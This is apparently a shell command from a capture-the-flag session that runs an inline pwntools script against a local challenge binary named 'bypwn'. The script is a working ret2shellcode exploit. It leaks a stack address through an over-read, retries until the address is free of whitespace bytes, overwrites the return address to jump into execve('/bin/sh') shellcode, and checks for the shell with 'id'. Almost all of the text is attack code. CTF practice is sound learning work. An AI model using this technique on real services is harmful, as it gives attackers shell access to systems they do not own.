cd /home/kali/ctf/bypwn
python3 <<'PYEOF'
from pwn import *

context(arch='amd64', os='linux', log_level='info')

# NX off, PIE off -> ret2shellcode. Leak main_rbp via strdup over-read, retry ASLR
# until the leaked stack address has no whitespace byte (scanf %s stops on whitespace).
shellcode = asm(shellcraft.sh())   # execve('/bin///sh', ['sh'], 0)
WHITESPACE = b" \t\n\x0b\x0c\r"

def run_once(attempt):
    io = process('./bypwn')
    io.recvuntil(b'well you input:\n')
    io.send(b'A'*32)
    io.recvuntil(b'check it, ')
    data = io.recvn(38)
    io.recvuntil(b'EASY PWN PWN PWN~\n')
    leak = data[32:38]
    main_rbp = u64(leak + b'\x00\x00')
    shellcode_addr = main_rbp + 0x10
    payload = b'A'*0x58 + p64(shellcode_addr) + shellcode
    if any(c in WHITESPACE for c in p64(shellcode_addr)[:6]):
        io.close()
        return None
    log.info('attempt=%d main_rbp=%#x shellcode_addr=%#x' % (attempt, main_rbp, shellcode_addr))
    io.sendline(payload)
    return io

for attempt in range(500):
    io = run_once(attempt)
    if io is None:
        continue
    io.sendline(b'echo PWNED_$((6*7)); id; exit')
    try:
        r = io.recvall(timeout=3)
    except Exception as e:
        log.warning('recv error: %s' % e)
        io.close()
        continue
    io.close()
    if b'PWNED_42' in r and b'uid=' in r:
        log.success('SHELL ACHIEVED on attempt %d' % attempt)
        print('---- OUTPUT ----')
        print(r.decode('latin-1', errors='replace'))
        break
    else:
        log.info('attempt %d failed, output: %r' % (attempt, r[:200]))
PYEOF
